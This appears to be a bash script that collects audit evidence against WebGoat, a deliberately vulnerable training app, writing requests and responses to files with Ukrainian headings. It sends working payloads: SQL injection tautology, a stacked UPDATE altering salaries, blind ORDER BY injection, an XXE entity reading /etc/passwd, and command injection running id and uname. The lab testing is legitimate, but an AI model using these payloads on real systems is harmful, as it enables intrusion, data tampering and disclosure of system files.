#!/bin/bash
set -u
BASE="${WEBGOAT_URL:-http://127.0.0.1:8080/WebGoat}"
OUT="${OUT_DIR:-./evidence}"
U="${WEBGOAT_USER:-rgrauditor}"
P="${WEBGOAT_PASS:-audit12345}"
J="$(mktemp)"
mkdir -p "$OUT"

curl -s -c "$J" -o /dev/null "$BASE/registration"
curl -s -b "$J" -c "$J" -o /dev/null "$BASE/register.mvc" -X POST \
  --data-urlencode "username=$U" --data-urlencode "password=$P" \
  --data-urlencode "matchingPassword=$P" --data-urlencode "agree=agree"
curl -s -c "$J" -o /dev/null "$BASE/login"
curl -s -b "$J" -c "$J" -o /dev/null "$BASE/login" -X POST \
  --data-urlencode "username=$U" --data-urlencode "password=$P"

hdr() {
  {
    echo "### Запит"
    echo "$1"
    echo "Cookie: JSESSIONID=<сесія автентифікованого користувача $U>"
    echo
    echo "### Корисне навантаження"
    echo "$2"
    echo
    echo "### Відповідь"
  } > "$OUT/$3.txt"
}

hdr "POST /WebGoat/SqlInjection/assignment5a" "account=Smith'   operator=or   injection='1'='1" sqli_5a
curl -s -b "$J" -w $'\n--- HTTP %{http_code}' -X POST "$BASE/SqlInjection/assignment5a" \
  --data-urlencode "account=Smith'" --data-urlencode "operator=or" --data-urlencode "injection='1'='1" >> "$OUT/sqli_5a.txt"

PAY9="3SL99A'; UPDATE employees SET salary=999999 WHERE last_name='Smith"
hdr "POST /WebGoat/SqlInjection/attack9" "name=Smith   auth_tan=$PAY9" sqli_9
curl -s -b "$J" -w $'\n--- HTTP %{http_code}' -X POST "$BASE/SqlInjection/attack9" \
  --data-urlencode "name=Smith" --data-urlencode "auth_tan=$PAY9" >> "$OUT/sqli_9.txt"

hdr "GET /WebGoat/SqlInjectionMitigations/servers?column=<вираз>" "column=(case when (1=1) then hostname else ip end)" sqli_orderby
curl -s -b "$J" -G -w $'\n--- HTTP %{http_code}' "$BASE/SqlInjectionMitigations/servers" \
  --data-urlencode "column=(case when (1=1) then hostname else ip end)" >> "$OUT/sqli_orderby.txt"

{
  echo "### Доказ сліпої ін'єкції: булева умова в ORDER BY змінює порядок рядків"
  echo
  echo "# column=(case when (1=1) then hostname else ip end):"
  curl -s -b "$J" -G "$BASE/SqlInjectionMitigations/servers" \
    --data-urlencode "column=(case when (1=1) then hostname else ip end)" \
    | python3 -c "import json,sys;d=json.load(sys.stdin);print(*((' ',d[0]['hostname'],d[0]['ip']) if isinstance(d,list) else (' HTTP',d.get('status'))))"
  echo "# column=(case when (1=2) then hostname else ip end):"
  curl -s -b "$J" -G "$BASE/SqlInjectionMitigations/servers" \
    --data-urlencode "column=(case when (1=2) then hostname else ip end)" \
    | python3 -c "import json,sys;d=json.load(sys.stdin);print(*((' ',d[0]['hostname'],d[0]['ip']) if isinstance(d,list) else (' HTTP',d.get('status'))))"
} > "$OUT/sqli_orderby_blind.txt"

XML='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE comment [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>'
hdr "POST /WebGoat/xxe/simple   Content-Type: application/xml" "$XML" xxe_file
curl -s -b "$J" -w $'\n--- HTTP %{http_code}' -X POST "$BASE/xxe/simple" \
  -H "Content-Type: application/xml" --data-binary "$XML" >> "$OUT/xxe_file.txt"

{
  echo "### Запит"
  echo "GET /WebGoat/xxe/comments"
  echo "Cookie: JSESSIONID=<сесія автентифікованого користувача $U>"
  echo
  echo "### Відповідь"
  curl -s -b "$J" -w $'\n--- HTTP %{http_code}' "$BASE/xxe/comments"
} > "$OUT/xxe_file_readback.txt"

curl -s -b "$J" -o /dev/null -X POST "$BASE/CommandInjection/safety" \
  --data-urlencode "ack=I understand commands will execute"
PAYC="cats; id; uname -a"
hdr "POST /WebGoat/CommandInjection/task3/search" "title=$PAYC" cmdi_task3
curl -s -b "$J" -w $'\n--- HTTP %{http_code}' -X POST "$BASE/CommandInjection/task3/search" \
  --data-urlencode "title=$PAYC" >> "$OUT/cmdi_task3.txt"

rm -f "$J"
echo "Докази збережено в $OUT"
